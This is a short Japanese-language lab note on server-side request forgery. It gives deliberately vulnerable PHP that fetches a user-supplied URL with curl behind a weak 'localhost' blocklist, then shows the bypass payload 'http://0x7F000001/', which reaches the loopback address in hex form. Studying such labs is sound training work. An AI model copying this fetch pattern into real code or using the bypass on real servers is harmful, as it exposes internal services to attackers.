## SSRF

.をサニタイズする&localhostをフィルタする


## 脆弱なソースコード(php)

```
<?php
error_reporting(0);
$url = $_GET["url"];
if ($url !== "https://bogus.jp/"){
    $url = preg_replace("/[^a-zA-Z0-9\/:]+/u", "👻", $url); //Super sanitizing
}
if(stripos($url,"localhost") !== false || stripos($url,"apache") !== false){
    die("do not hack me!");
}
echo "URL: ".$url."<br>";
$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, $url);
curl_setopt($ch, CURLOPT_CONNECTTIMEOUT_MS, 2000);
curl_setopt($ch, CURLOPT_PROTOCOLS, CURLPROTO_HTTP | CURLPROTO_HTTPS);
echo "<iframe srcdoc='";
curl_exec($ch);
echo "' width='750' height='500'></iframe>";
curl_close($ch);
?>
```

## 攻撃方法

`/ssrf-02.php?url=http://0x7F000001/`

